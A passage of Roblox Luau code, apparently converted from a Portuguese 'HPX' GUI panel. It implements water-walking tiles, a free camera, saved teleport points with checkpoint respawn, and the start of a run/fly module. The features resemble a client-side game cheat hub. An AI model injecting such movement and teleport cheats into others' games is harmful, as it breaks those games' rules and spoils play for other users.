		end)
		local count = math.min(#surfaces, CONFIG.MaxWaterTiles)
		for index = 1, count do
			local tile = state.tiles[index]
			if not tile then
				tile = Instance.new("Part")
				tile.Name = "RoVibesWaterTile"
				tile.Anchored = true
				tile.CanCollide = true
				tile.CanQuery = false
				tile.CanTouch = false
				tile.Transparency = 1
				tile.Size = Vector3.new(CONFIG.WaterTile, 1, CONFIG.WaterTile)
				tile.Parent = workspace
				state.tiles[index] = tile
			end
			local surface = surfaces[index]
			tile.CFrame = CFrame.new(surface.x, surface.y - 0.5, surface.z)
			tile.CanCollide = true
		end
		for index = count + 1, #state.tiles do
			state.tiles[index].CanCollide = false
		end

		local humanoid = character:FindFirstChildOfClass("Humanoid")
		if count > 0 and humanoid and humanoid:GetState() == Enum.HumanoidStateType.Swimming then
			local velocity = rootPart.AssemblyLinearVelocity
			rootPart.AssemblyLinearVelocity = Vector3.new(velocity.X, 48, velocity.Z)
		end
	end

	local function clearWater()
		disconnectFeatures()

		for _, tile in ipairs(state.tiles) do
			if tile and tile.Parent then
				tile:Destroy()
			end
		end
		table.clear(state.tiles)

		for part, previous in pairs(state.changedParts) do
			if part.Parent then
				pcall(function()
					part.CanCollide = previous
				end)
			end
		end
		state.changedParts = setmetatable({}, { __mode = "k" })
		state.waterClock = 0
	end

	local function setButton(active)
		button.BackgroundColor3 = active and activeColor or originalColor
		button:SetAttribute("HPXWaterActive", active)
	end

	local function setActive(active)
		clearWater()
		activeState = active == true
		state.active = activeState
		env.RoVibesWaterActive = activeState

		if activeState then
			task.spawn(function()
				local count = 0
				for _, descendant in ipairs(workspace:GetDescendants()) do
					if not state.alive or not state.active then
						return
					end
					scanWaterPart(descendant)
					count += 1
					if count % 400 == 0 then
						task.wait()
					end
				end
			end)

			connectTo(state.featureConns, workspace.DescendantAdded, scanWaterPart)
			connectTo(state.featureConns, RunService.Heartbeat, function(deltaTime)
				if not state.alive or not state.active then
					return
				end
				state.waterClock += deltaTime
				if state.waterClock < CONFIG.WaterInterval then
					return
				end
				state.waterClock = 0
				local ok, err = pcall(waterStep)
				if not ok then
					warn("[HPX Agua] Falha: " .. tostring(err))
				end
			end)
		end

		setButton(activeState)
	end

	local function shutdown()
		if not state.alive then
			return
		end
		state.alive = false
		state.active = false
		clearWater()
		disconnectBucket(state.uiConns)
		setButton(false)

	end

	connectTo(state.uiConns, button.Executar.Event, function()
	    if state.alive then
			setActive(not activeState)
		end
	end)

	connectTo(state.uiConns, button.Destroying, shutdown)
	setActive(activeState)

end
local function ALVYRU_fake_script() -- Fake Script: StarterGui.HPX.mainFrame.Movimento.Acoes.CmdCameraLivre.AcaoCameraLivre
    local script = Instance.new("LocalScript")
    script.Name = "AcaoCameraLivre"
    script.Parent = Converted["_CmdCameraLivre"]
    local req = require
    local require = function(obj)
        local fake = fake_module_scripts[obj]
        if fake then
            return fake()
        end
        return req(obj)
    end

	-- LocalScript para ficar dentro do CamLivreButton.
	-- Usa o keybutton (ou um TextBox/TextButton de atalho) dentro do botão.
	-- Controles da câmera: WASD, Espaço, Ctrl, Shift e botão direito do mouse.

	local Players = game:GetService("Players")
	local UserInputService = game:GetService("UserInputService")
	local ContextActionService = game:GetService("ContextActionService")
	local RunService = game:GetService("RunService")

	local player = Players.LocalPlayer
	local playerGui = player:WaitForChild("PlayerGui")

	---------------------------------------------------
	-- REFERÊNCIAS DO PAINEL
	---------------------------------------------------

	local cameraButton = script.Parent
	local panelFrame = cameraButton.Parent

	if not cameraButton:IsA("TextButton") then
		warn("camera_livre.lua precisa ficar dentro de um TextButton.")
		return
	end

	local mainFrame = cameraButton:FindFirstAncestor("mainFrame")


	---------------------------------------------------
	-- CONFIGURAÇÕES
	---------------------------------------------------

	local NORMAL_SPEED = 42
	local FAST_SPEED = 110
	local MOUSE_SENSITIVITY = 0.0050
	local MOVEMENT_RESPONSE = 14
	local ROTATION_RESPONSE = 20
	local MIN_PITCH = math.rad(-85)
	local MAX_PITCH = math.rad(85)
	local RENDER_NAME = "HPX_FreeCamera"
	local BLOCK_ACTION = "HPX_FreeCameraBlockMovement"

	---------------------------------------------------
	-- VARIÁVEIS
	---------------------------------------------------

	local cameraEnabled = false

	local fast = false
	local rotating = false
	local keys = {}

	local camera
	local savedCameraType
	local savedCameraSubject
	local savedCameraCFrame
	local savedFieldOfView
	local cameraPosition
	local cameraVelocity = Vector3.zero
	local yaw = 0
	local pitch = 0
	local targetYaw = 0
	local targetPitch = 0

	---------------------------------------------------
	-- CORES DO BOTÃO
	---------------------------------------------------

	local originalColor = cameraButton.BackgroundColor3
	local activeColor = Color3.fromRGB(0, 170, 0)

	local function updateButton()
		if cameraEnabled then
			cameraButton.BackgroundColor3 = activeColor
		else
			cameraButton.BackgroundColor3 = originalColor
		end
	end

	---------------------------------------------------
	-- TEXTO DO ATALHO
	---------------------------------------------------

	local function stopRotating()
		rotating = false
		UserInputService.MouseBehavior = Enum.MouseBehavior.Default
		UserInputService.MouseIconEnabled = true
	end

	local function blockMovement()
		if UserInputService:GetFocusedTextBox() then
			return Enum.ContextActionResult.Pass
		end

		return Enum.ContextActionResult.Sink
	end

	local function isCameraKey(keyCode)
		return keyCode == Enum.KeyCode.W
			or keyCode == Enum.KeyCode.A
			or keyCode == Enum.KeyCode.S
			or keyCode == Enum.KeyCode.D
			or keyCode == Enum.KeyCode.Space
			or keyCode == Enum.KeyCode.LeftControl
			or keyCode == Enum.KeyCode.RightControl
			or keyCode == Enum.KeyCode.LeftShift
			or keyCode == Enum.KeyCode.RightShift
	end

	local function enableFreeCamera()
		if cameraEnabled then
			return
		end

		camera = workspace.CurrentCamera
		if not camera then
			return
		end

		savedCameraType = camera.CameraType
		savedCameraSubject = camera.CameraSubject
		savedCameraCFrame = camera.CFrame
		savedFieldOfView = camera.FieldOfView

		cameraPosition = camera.CFrame.Position
		pitch, yaw = camera.CFrame:ToOrientation()
		targetPitch = pitch
		targetYaw = yaw
		cameraVelocity = Vector3.zero

		cameraEnabled = true
		camera.CameraType = Enum.CameraType.Scriptable

		ContextActionService:BindActionAtPriority(
			BLOCK_ACTION,
			blockMovement,
			false,
			Enum.ContextActionPriority.High.Value,
			Enum.KeyCode.W,
			Enum.KeyCode.A,
			Enum.KeyCode.S,
			Enum.KeyCode.D,
			Enum.KeyCode.Space,
			Enum.KeyCode.LeftControl,
			Enum.KeyCode.RightControl,
			Enum.KeyCode.LeftShift,
			Enum.KeyCode.RightShift
		)

		updateButton()

		RunService:BindToRenderStep(RENDER_NAME, Enum.RenderPriority.Camera.Value + 1, function(deltaTime)
			if not cameraEnabled or not camera or camera ~= workspace.CurrentCamera then
				return
			end

			local horizontal = 0
			local vertical = 0
			local depth = 0

			if keys[Enum.KeyCode.A] then
				horizontal -= 1
			end
			if keys[Enum.KeyCode.D] then
				horizontal += 1
			end
			if keys[Enum.KeyCode.Space] then
				vertical += 1
			end
			if keys[Enum.KeyCode.LeftControl] or keys[Enum.KeyCode.RightControl] then
				vertical -= 1
			end
			if keys[Enum.KeyCode.W] then
				depth -= 1
			end
			if keys[Enum.KeyCode.S] then
				depth += 1
			end

			local movement = Vector3.new(horizontal, 0, depth)
			if movement.Magnitude > 1 then
				movement = movement.Unit
			end

			-- Usa também a inclinação vertical: W segue exatamente a direção
			-- para onde a câmera está olhando, como no Roblox Studio.
			local cameraRotation = CFrame.fromOrientation(pitch, yaw, 0)
			local worldMovement = cameraRotation:VectorToWorldSpace(movement)
			worldMovement += Vector3.new(0, vertical, 0)

			local speed = fast and FAST_SPEED or NORMAL_SPEED
			local targetVelocity = worldMovement * speed
			local movementAlpha = 1 - math.exp(-MOVEMENT_RESPONSE * deltaTime)
			cameraVelocity = cameraVelocity:Lerp(targetVelocity, movementAlpha)
			cameraPosition += cameraVelocity * deltaTime

			local rotationAlpha = 1 - math.exp(-ROTATION_RESPONSE * deltaTime)
			yaw += (targetYaw - yaw) * rotationAlpha
			pitch += (targetPitch - pitch) * rotationAlpha

			camera.CFrame = CFrame.new(cameraPosition)
				* CFrame.fromOrientation(pitch, yaw, 0)
		end)
	end

	local function disableFreeCamera()
		if not cameraEnabled then
			return
		end

		cameraEnabled = false
		fast = false
		keys = {}
		cameraVelocity = Vector3.zero
		stopRotating()

		RunService:UnbindFromRenderStep(RENDER_NAME)
		ContextActionService:UnbindAction(BLOCK_ACTION)

		camera = workspace.CurrentCamera
		if camera then
			camera.CameraType = savedCameraType or Enum.CameraType.Custom

			if savedCameraSubject then
				camera.CameraSubject = savedCameraSubject
			end

			if savedCameraCFrame then
				camera.CFrame = savedCameraCFrame
			end

			if savedFieldOfView then
				camera.FieldOfView = savedFieldOfView
			end
		end

		updateButton()
	end

	local function toggleFreeCamera()
		if cameraEnabled then
			disableFreeCamera()
		else
			enableFreeCamera()
		end
	end

	---------------------------------------------------
	-- BOTÃO PRINCIPAL
	---------------------------------------------------

	cameraButton.Executar.Event:Connect(function()
		toggleFreeCamera()
	end)
	UserInputService.InputBegan:Connect(function(input, gameProcessed)
		if input.UserInputType == Enum.UserInputType.Keyboard then

			if UserInputService:GetFocusedTextBox() then
				return
			end

			if not cameraEnabled then
				return
			end

			-- O ContextActionService pode marcar WASD como processado.
			if isCameraKey(input.KeyCode) then
				if input.KeyCode == Enum.KeyCode.LeftShift
					or input.KeyCode == Enum.KeyCode.RightShift then
					fast = true
				else
					keys[input.KeyCode] = true
				end
			elseif gameProcessed then
				return
			end

		elseif input.UserInputType == Enum.UserInputType.MouseButton2 then
			if not cameraEnabled or UserInputService:GetFocusedTextBox() then
				return
			end

			rotating = true
			UserInputService.MouseBehavior = Enum.MouseBehavior.LockCenter
			UserInputService.MouseIconEnabled = false
		end
	end)

	UserInputService.InputEnded:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.MouseButton2 then
			stopRotating()
			return
		end

		if input.KeyCode == Enum.KeyCode.LeftShift
			or input.KeyCode == Enum.KeyCode.RightShift then
			fast = false
		else
			keys[input.KeyCode] = nil
		end
	end)

	UserInputService.InputChanged:Connect(function(input)
		if not cameraEnabled
			or not rotating
			or input.UserInputType ~= Enum.UserInputType.MouseMovement then
			return
		end

		targetYaw -= input.Delta.X * MOUSE_SENSITIVITY
		targetPitch = math.clamp(
			targetPitch - input.Delta.Y * MOUSE_SENSITIVITY,
			MIN_PITCH,
			MAX_PITCH
		)
	end)

	---------------------------------------------------
	-- LIMPEZA
	---------------------------------------------------

	script.Destroying:Connect(function()

		if cameraEnabled then
			disableFreeCamera()
		end
	end)

	---------------------------------------------------
	-- INICIAR
	---------------------------------------------------

	updateButton()


end
local function IFSY_fake_script() -- Fake Script: StarterGui.HPX.mainFrame.Movimento.Acoes.CmdMarcar.AcaoMarcar
    local script = Instance.new("LocalScript")
    script.Name = "AcaoMarcar"
    script.Parent = Converted["_CmdMarcar"]
    local req = require
    local require = function(obj)
        local fake = fake_module_scripts[obj]
        if fake then
            return fake()
        end
        return req(obj)
    end

	-- HPX Point V7 | LocalScript dentro de pointButton
	-- Para uso em sua própria experiência no Roblox Studio.
	local Players = game:GetService('Players')
	local RunService = game:GetService('RunService')
	local TweenService = game:GetService('TweenService')
	local UIS = game:GetService('UserInputService')
	local player = Players.LocalPlayer
	local pointButton = script.Parent
	local original = pointButton.BackgroundColor3
	local open = false
	local saved = {}
	local markers = {}
	local placing = nil
	local armedAt = 0
	local folder = Instance.new('Folder')
	folder.Name = 'HPX_PointModels'
	folder.Parent = workspace
	local mainGui = pointButton:FindFirstAncestorOfClass('ScreenGui')
	if mainGui then mainGui.ResetOnSpawn = false end
	local gui = Instance.new('ScreenGui')
	gui.Name = 'HPX_PointGui'
	gui.ResetOnSpawn = false
	gui.DisplayOrder = 50
	gui.Enabled = false
	gui.Parent = player:WaitForChild('PlayerGui')
	local function make(class, parent, props)
		local obj = Instance.new(class)
		for k,v in pairs(props) do obj[k] = v end
		obj.Parent = parent
		return obj
	end
	local function round(obj, r)
		make('UICorner', obj, {CornerRadius=UDim.new(0,r or 8)})
	end
	local function color(r,g,b) return Color3.fromRGB(r,g,b) end
	local white = color(240,243,255)
	gui.IgnoreGuiInset=true
	local Lighting=game:GetService('Lighting')
	local pointPlayerGui=player:WaitForChild('PlayerGui')
	for _,child in ipairs(pointPlayerGui:GetChildren()) do
		if child~=gui and child.Name=='HPX_PointGui' then child:Destroy() end
	end
	local oldPointBlur=Lighting:FindFirstChild('HPX_PointBlur')
	if oldPointBlur then oldPointBlur:Destroy() end
	for _,child in ipairs(workspace:GetChildren()) do
		if child~=folder and child.Name=='HPX_PointModels' then child:Destroy() end
	end
	local blur=make('BlurEffect',Lighting,{Name='HPX_PointBlur',Size=0,Enabled=false})
	local frame=make('Frame',gui,{AnchorPoint=Vector2.new(.5,.5),Position=UDim2.fromScale(.60,.5),Size=UDim2.fromOffset(390,220),BackgroundTransparency=1})
	local scale=make('UIScale',frame,{Scale=1})
	local function resize()
		local cam=workspace.CurrentCamera
		if cam then scale.Scale=math.max(.1,math.min(1,(cam.ViewportSize.X-30)/390,(cam.ViewportSize.Y-100)/220)) end
	end
	resize()
	local cameraConnection=workspace.CurrentCamera and workspace.CurrentCamera:GetPropertyChangedSignal('ViewportSize'):Connect(resize)
	local function label(parent,text,x,y,w,h,size,tint)
		return make('TextLabel',parent,{Position=UDim2.fromOffset(x,y),Size=UDim2.fromOffset(w,h),BackgroundTransparency=1,Text=text,TextColor3=tint or white,TextSize=size,Font=Enum.Font.GothamBold,ZIndex=5})
	end
	local status=label(frame,'Clique em um ponto • 1-4 usa • E marca • X apaga',-30,528,580,28,15,color(190,210,255))
	local hint=label(frame,'HPX  /  POINT',0,-38,520,30,24,color(83,151,255))
	status.Text=''
	local rows={}
	local chosen=nil
	local blurTween
	local function setOpen(v)
		if open==v then return end
		open=v; gui.Enabled=v
		chosen=nil
		pointButton.BackgroundColor3=v and color(0,170,0) or original
		if blurTween then blurTween:Cancel() end
		if v then
			status.Text="Clique em um ponto • 1-4 usa • E marca • X apaga"
			resize()
			status.Text='1-4 IR  |  E marcar  |  X apagar'
			blur.Enabled=false
		end
		blur.Size=0
	end
	-- Painel compacto: pontos e spawn no mesmo estilo.
	local sectors={}
	local slotButtons={}
	local slots={1,2,3,4,0}
	local panel=make('Frame',frame,{Name='PointPanel',AnchorPoint=Vector2.new(.5,.5),Position=UDim2.fromScale(.5,.5),Size=UDim2.fromOffset(390,220),BackgroundColor3=color(15,24,43),BorderSizePixel=0,ZIndex=2})
	round(panel,14)
	make('UIStroke',panel,{Color=color(55,150,235),Thickness=1.5,Transparency=.1})
	hint.Parent=panel
	hint.Position=UDim2.fromOffset(18,12)
	hint.Size=UDim2.fromOffset(270,28)
	hint.Text='HPX  /  POINT'
	hint.TextXAlignment=Enum.TextXAlignment.Left
	hint.TextSize=20
	hint.Visible=false
	hint:Destroy()
	local closeButton=make('TextButton',panel,{Position=UDim2.fromOffset(318,12),Size=UDim2.fromOffset(28,28),BackgroundColor3=color(32,46,70),BorderSizePixel=0,Text='×',TextColor3=white,Font=Enum.Font.GothamBold,TextSize=20,ZIndex=8,AutoButtonColor=false})
	round(closeButton,8)
	closeButton.Activated:Connect(function() setOpen(false) end)
	closeButton.Visible=false
	closeButton:Destroy()
	make('Frame',panel,{Visible=false,Position=UDim2.fromOffset(0,0),Size=UDim2.fromOffset(0,0),BackgroundColor3=color(55,85,125),BorderSizePixel=0,ZIndex=3})
	local rowsFrame=make('Frame',panel,{Position=UDim2.fromOffset(12,12),Size=UDim2.fromOffset(366,150),BackgroundTransparency=1,ZIndex=3})
	make('UIGridLayout',rowsFrame,{CellSize=UDim2.fromOffset(177,42),CellPadding=UDim2.fromOffset(8,8),FillDirection=Enum.FillDirection.Horizontal,FillDirectionMaxCells=2,SortOrder=Enum.SortOrder.LayoutOrder})
	local function createRow(slot)
		local row=make('Frame',rowsFrame,{Name='PointRow'..slot,BackgroundColor3=color(24,35,57),BorderSizePixel=0,ZIndex=4,LayoutOrder=slot==0 and 5 or slot})
		round(row,10)
		local icon=label(row,'?',10,10,18,22,16,color(150,175,205))
		local name=label(row,slot==0 and 'SPAWN' or 'P'..slot,28,10,58,22,14,white)
		name.TextXAlignment=Enum.TextXAlignment.Left
		local action=make('TextButton',row,{Position=UDim2.fromOffset(70,7),Size=UDim2.fromOffset(55,30),BackgroundColor3=color(64,82,110),BorderSizePixel=0,Text='MARCAR',TextColor3=white,Font=Enum.Font.GothamBold,TextSize=10,ZIndex=6,AutoButtonColor=false})
		round(action,8)
		action.Position=UDim2.fromOffset(92,7)
		action.Size=UDim2.fromOffset(58,28)
		action.TextSize=10
		local trash=make('TextButton',row,{Position=UDim2.fromOffset(128,7),Size=UDim2.fromOffset(24,30),BackgroundColor3=color(100,40,55),BorderSizePixel=0,Text='??',TextColor3=white,Font=Enum.Font.GothamBold,TextSize=13,ZIndex=6,AutoButtonColor=false,Visible=false})
		round(trash,8)
		trash.Position=UDim2.fromOffset(154,7)
		trash.Size=UDim2.fromOffset(22,28)
		trash.Text='X'
		trash.TextSize=14
		sectors[slot]={row=row,icon=icon,name=name,action=action,trash=trash}
		slotButtons[slot]=action
	end
	for _,slot in ipairs(slots) do createRow(slot) end
	-- A linha SPAWN usa o mesmo layout dos outros pontos.
	local oldSpawnButton
	local spawnButton=make('TextButton',panel,{Position=UDim2.fromOffset(18,170),Size=UDim2.fromOffset(324,32),BackgroundColor3=color(39,77,143),BorderSizePixel=0,Text='SPAWN  •  MARCAR',TextColor3=white,Font=Enum.Font.GothamBold,TextSize=12,ZIndex=6,AutoButtonColor=false})
	round(spawnButton,8)
	oldSpawnButton=spawnButton
	oldSpawnButton:Destroy()
	spawnButton=slotButtons[0]
	round(spawnButton,8)
	status.Parent=panel
	status.Position=UDim2.fromOffset(12,178)
	status.Size=UDim2.fromOffset(366,24)
	status.TextXAlignment=Enum.TextXAlignment.Center
	status.TextSize=10
	local hubHint={Text=''}
	local function current()
		local char=player.Character
		local hum=char and char:FindFirstChildOfClass('Humanoid')
		if char and hum and hum.Health>0 and char:FindFirstChild('HumanoidRootPart') then return char end
	end
	local function removeMarker(i)
		if markers[i] then markers[i].model:Destroy(); markers[i].base:Destroy(); markers[i]=nil end
	end
	local function part(parent, size, cf, tint, shape, material)
		return make('Part',parent,{Size=size,CFrame=cf,Color=tint,Shape=shape or Enum.PartType.Block,Material=material or Enum.Material.SmoothPlastic,Anchored=true,CanCollide=false,CanTouch=false,CanQuery=false,CastShadow=false})
	end
	local function marker(i, pos)
		removeMarker(i)
		local redPin=color(245,48,72)
		local metal=color(185,204,222)
		local model=make('Model',folder,{Name=i==0 and 'Spawn' or 'Point'..i})
		local base=make('Model',folder,{Name='Base'..i})
		local origin=CFrame.new(pos)
		for j=0,23 do
			local angle=j*math.pi/12
			local segment=part(base,Vector3.new(.32,.055,.08),origin*CFrame.Angles(0,angle,0)*CFrame.new(0,.045,-1.05),redPin,nil,Enum.Material.Neon)
			segment.Transparency=.18
		end
		local pivot=part(model,Vector3.new(.05,.05,.05),CFrame.new(),redPin)
		pivot.Transparency=1
		model.PrimaryPart=pivot
		if i==0 then
			part(model,Vector3.new(.09,1.15,.09),CFrame.new(0,.65,0),metal)
			-- Flat triangular pennant: horizontal strips form a pointed flag.
			for j=0,11 do
				local width=.72*(1-j/12)
				part(model,Vector3.new(.066,width,.06),CFrame.new(.045+(j+.5)*.065,.91,0),redPin,nil,Enum.Material.SmoothPlastic)
			end

		else
			-- Rounded head and tapered stem, all actual world geometry.
			part(model,Vector3.new(.62,.62,.62),CFrame.new(0,1.03,0),redPin,Enum.PartType.Ball,Enum.Material.Neon)
			for j=1,7 do
				local w=.045+j*.045
				part(model,Vector3.new(w,.12,w),CFrame.new(0,.12+j*.085,0),redPin,Enum.PartType.Ball)
			end
		end
		model:PivotTo(origin)
		markers[i]={model=model,base=base,pos=pos}
	end
	local animation=RunService.RenderStepped:Connect(function()
		local t=os.clock()
		for i,m in pairs(markers) do
			m.model:PivotTo(CFrame.new(m.pos+Vector3.new(0,.15+math.sin(t*2+i)*.12,0))*CFrame.Angles(0,t*1.5,0))
		end
	end)
	local function refresh(i)
		local pos=saved[i]
		if sectors[i] then
			sectors[i].icon.TextColor3=pos and color(0,225,125) or color(150,175,205)
			sectors[i].action.Text=pos and 'IR' or 'MARCAR'
			sectors[i].action.BackgroundColor3=pos and color(35,118,190) or color(64,82,110)
			sectors[i].trash.Visible=pos~=nil
		end
	end
	local function save(i)
		placing=i; armedAt=os.clock()
		status.Text='Clique no chão • ESC cancela'
	end
	local onClearSpawn
	local function clear(i)
		saved[i]=nil; removeMarker(i); refresh(i)
		if placing==i then placing=nil end
		if i==0 and onClearSpawn then onClearSpawn() end
		status.Text='Local removido'
	end
	local function move(char,pos)
		local root=char:FindFirstChild('HumanoidRootPart')
		local hum=char:FindFirstChildOfClass('Humanoid')
		if not root or not hum or hum.Health<=0 then return end
		local height=hum.HipHeight+root.Size.Y/2+.15
		if hum.RigType==Enum.HumanoidRigType.R6 then
			local leg=char:FindFirstChild('Left Leg')
			height=root.Size.Y/2+(leg and leg.Size.Y or 2)+.15
		end
		local target=CFrame.new(pos+Vector3.new(0,height,0))*root.CFrame.Rotation
		local offset=root.CFrame:ToObjectSpace(char:GetPivot())
		root.AssemblyLinearVelocity=Vector3.zero; root.AssemblyAngularVelocity=Vector3.zero
		char:PivotTo(target*offset)
		root.AssemblyLinearVelocity=Vector3.zero; root.AssemblyAngularVelocity=Vector3.zero
	end
	local function tp(i)
		local char=current()
		if not saved[i] then status.Text='Marque um local primeiro'; return end
		if not char then status.Text='Personagem indisponível'; return end
		move(char,saved[i]); status.Text='Teleportado para Point '..i
	end
	UIS.InputBegan:Connect(function(input,processed)
		if placing==nil then return end
		if input.KeyCode==Enum.KeyCode.Escape then placing=nil; status.Text='Marcação cancelada'; return end
		if processed or os.clock()-armedAt<.15 then return end
		if input.UserInputType~=Enum.UserInputType.MouseButton1 and input.UserInputType~=Enum.UserInputType.Touch then return end
		local cam=workspace.CurrentCamera
		if not cam then return end
		local ray=cam:ScreenPointToRay(input.Position.X,input.Position.Y)
		local params=RaycastParams.new()
		params.FilterType=Enum.RaycastFilterType.Exclude
		local exclude={folder}
		if player.Character then table.insert(exclude,player.Character) end
		params.FilterDescendantsInstances=exclude
		local hit=workspace:Raycast(ray.Origin,ray.Direction*1000,params)
		if not hit or hit.Normal.Y<.55 then status.Text='Escolha uma superfície de chão'; return end
		local i=placing; placing=nil; saved[i]=hit.Position
		marker(i,hit.Position); refresh(i)
		status.Text=i==0 and 'Checkpoint marcado' or ('Point '..i..' marcado')
	end)
	local function paint(slot)
		for k,sector in pairs(sectors) do
			local selected=k==slot
			local marked=saved[k]~=nil
			sector.row.BackgroundColor3=selected and color(30,70,110) or color(24,35,57)
			sector.icon.TextColor3=marked and color(0,225,125) or color(150,175,205)
			sector.action.Text=marked and 'IR' or 'MARCAR'
			sector.action.BackgroundColor3=marked and color(35,118,190) or color(64,82,110)
			sector.trash.Visible=marked
		end
		hubHint.Text=saved[slot] and 'E: remarcar • X: apagar' or 'E: marcar'
	end
	local function markSlot(i)
		setOpen(false); save(i)
	end
	for slot,button in pairs(slotButtons) do
		button.MouseEnter:Connect(function() if open then chosen=slot; paint(slot) end end)
		button.Activated:Connect(function()
			if not open then return end
			chosen=slot; paint(slot)
			if saved[slot] then tp(slot); setOpen(false) else markSlot(slot) end
		end)
		sectors[slot].trash.Activated:Connect(function()
			if open and saved[slot] then clear(slot); paint(slot) end
		end)
	end
	UIS.InputBegan:Connect(function(input,processed)
		if not open or UIS:GetFocusedTextBox() then return end
		if input.KeyCode==Enum.KeyCode.Escape then setOpen(false); return end
		if processed then return end
		local keySlots={[Enum.KeyCode.One]=1,[Enum.KeyCode.Two]=2,[Enum.KeyCode.Three]=3,[Enum.KeyCode.Four]=4,[Enum.KeyCode.Zero]=0}
		local slot=keySlots[input.KeyCode]
		if slot then
			chosen=slot; paint(slot)
			if slot==0 then markSlot(0) elseif saved[slot] then tp(slot); setOpen(false) else markSlot(slot) end
			return
		end
		if input.KeyCode==Enum.KeyCode.E and chosen then markSlot(chosen); return end
		if input.KeyCode==Enum.KeyCode.X and chosen and chosen~=0 and saved[chosen] then clear(chosen); paint(chosen); return end
	end)
	-- Efeito de morte inspirado no GTA, inteiramente local.
	local Lighting=game:GetService('Lighting')
	local SoundService=game:GetService('SoundService')
	local ContentProvider=game:GetService('ContentProvider')
	-- ID catalogado como GTAV death sound; depende das permissoes do jogo.
	local DEATH_SOUND_ID='rbxassetid://129366086605546'
	local deathSound=Instance.new('Sound')
	deathSound.Name='HPX_WastedSound'
	deathSound.SoundId=DEATH_SOUND_ID
	deathSound.Volume=.75
	deathSound.Looped=false
	deathSound.Parent=SoundService
	task.spawn(function()
		pcall(function() ContentProvider:PreloadAsync({deathSound}) end)
	end)
	local fadeGui=make('ScreenGui',player:WaitForChild('PlayerGui'),{
		Name='HPX_PointTransition',ResetOnSpawn=false,IgnoreGuiInset=true,DisplayOrder=1000,Enabled=false
	})
	local curtain=make('Frame',fadeGui,{
		Size=UDim2.fromScale(1,1),BackgroundColor3=color(12,8,10),
		BackgroundTransparency=1,BorderSizePixel=0,Active=false
	})
	local band=make('Frame',curtain,{
		AnchorPoint=Vector2.new(.5,.5),Position=UDim2.fromScale(.5,.5),
		Size=UDim2.fromScale(1,.21),BackgroundColor3=color(0,0,0),
		BackgroundTransparency=1,BorderSizePixel=0
	})
	make('UIGradient',band,{Rotation=90,Transparency=NumberSequence.new({
		NumberSequenceKeypoint.new(0,1),NumberSequenceKeypoint.new(.22,.1),
		NumberSequenceKeypoint.new(.78,.1),NumberSequenceKeypoint.new(1,1)})})
	local wasted=make('TextLabel',band,{
		Size=UDim2.fromScale(1,1),BackgroundTransparency=1,
		Text='SE FODEU',TextColor3=color(198,30,42),TextScaled=true,
		Font=Enum.Font.GothamBlack,TextTransparency=1,TextStrokeTransparency=1,
		TextStrokeColor3=color(15,0,0)
	})
	make('UITextSizeConstraint',wasted,{MinTextSize=20,MaxTextSize=92})
	local correction=make('ColorCorrectionEffect',Lighting,{
		Name='HPX_DeathColor',Enabled=false,Saturation=0,Contrast=0,Brightness=0
	})
	local tweens={}
	local deathConnection
	local generation=0
	local visualToken=0
	local function cancelTweens()
		for _,t in ipairs(tweens) do t:Cancel() end
		table.clear(tweens)
	end
	local function animate(obj,duration,props)
		local t=TweenService:Create(obj,TweenInfo.new(duration,Enum.EasingStyle.Quad,Enum.EasingDirection.Out),props)
		table.insert(tweens,t); t:Play()
	end
	local function hideEffect()
		visualToken+=1; cancelTweens()
		fadeGui.Enabled=false; correction.Enabled=false
		curtain.BackgroundTransparency=1; band.BackgroundTransparency=1
		wasted.TextTransparency=1; wasted.TextStrokeTransparency=1
		correction.Saturation=0; correction.Contrast=0; correction.Brightness=0
	end
	onClearSpawn=function()
		deathSound:Stop()
		hideEffect()
	end
	local function showDeath()
		hideEffect()
		deathSound:Stop()
		deathSound.TimePosition=0
		deathSound:Play()
		fadeGui.Enabled=true; correction.Enabled=true
		animate(curtain,.16,{BackgroundTransparency=.32})
		animate(band,.16,{BackgroundTransparency=.2})
		animate(wasted,.18,{TextTransparency=0,TextStrokeTransparency=.55})
		animate(correction,.2,{Saturation=-1,Contrast=.12,Brightness=-.07})
		local v=visualToken
		task.delay(10,function() if v==visualToken then hideEffect() end end)
	end
	local function reveal(token)
		if token~=generation or not fadeGui.Enabled then return end
		cancelTweens(); visualToken+=1
		local v=visualToken
		animate(curtain,.14,{BackgroundTransparency=1})
		animate(band,.14,{BackgroundTransparency=1})
		animate(wasted,.14,{TextTransparency=1,TextStrokeTransparency=1})
		animate(correction,.14,{Saturation=0,Contrast=0,Brightness=0})
		task.delay(.15,function() if v==visualToken then hideEffect() end end)
	end
	local function watchDeath(char,token)
		local hum=char:WaitForChild('Humanoid',8)
		if not hum or token~=generation or player.Character~=char then return end
		if deathConnection then deathConnection:Disconnect() end
		deathConnection=hum.Died:Connect(function()
			if saved[0] and token==generation then setOpen(false); showDeath() end
		end)
	end
	local respawnConnection=player.CharacterAdded:Connect(function(char)
		generation+=1
		local token=generation
		if deathConnection then deathConnection:Disconnect(); deathConnection=nil end
		task.spawn(watchDeath,char,token)
		if not saved[0] then reveal(token); return end
		local root=char:WaitForChild('HumanoidRootPart',8)
		local hum=char:WaitForChild('Humanoid',2)
		if token~=generation then return end
		if root and hum and player.Character==char and hum.Health>0 and saved[0] then
			-- Apenas um reposicionamento, sem espera fixa ou repetição.
			move(char,saved[0])
			local cam=workspace.CurrentCamera
			if cam and cam.CameraType~=Enum.CameraType.Scriptable then cam.CameraSubject=hum end
		end
		reveal(token)
	end)
	if player.Character then task.spawn(watchDeath,player.Character,generation) end
	pointButton.Executar.Event:Connect(function() setOpen(not open); if open then paint(chosen or 0) end end)
	UIS.WindowFocusReleased:Connect(function() setOpen(false) end)
	script.Destroying:Connect(function()
		setOpen(false); blur:Destroy()
		if cameraConnection then cameraConnection:Disconnect() end
		generation+=1
		respawnConnection:Disconnect()
		if deathConnection then deathConnection:Disconnect() end
		hideEffect()
		correction:Destroy()
		fadeGui:Destroy()
		animation:Disconnect()
		folder:Destroy()
		gui:Destroy()
	end)

	script.Destroying:Connect(function() deathSound:Destroy() end)

end
local function TIABW_fake_script() -- Fake Script: StarterGui.HPX.mainFrame.Movimento.Ajustes.CmdCorrer.AcaoCorrer
    local script = Instance.new("LocalScript")
    script.Name = "AcaoCorrer"
    script.Parent = Converted["_CmdCorrer"]
    local req = require
    local require = function(obj)
        local fake = fake_module_scripts[obj]
        if fake then
            return fake()
        end
        return req(obj)
    end

	-- HPX CORRER | Interface 100% Scale | LocalScript dentro de RunButton
	-- Mantem FlyAtivo, atalho exclusivo, speedBox e slider.
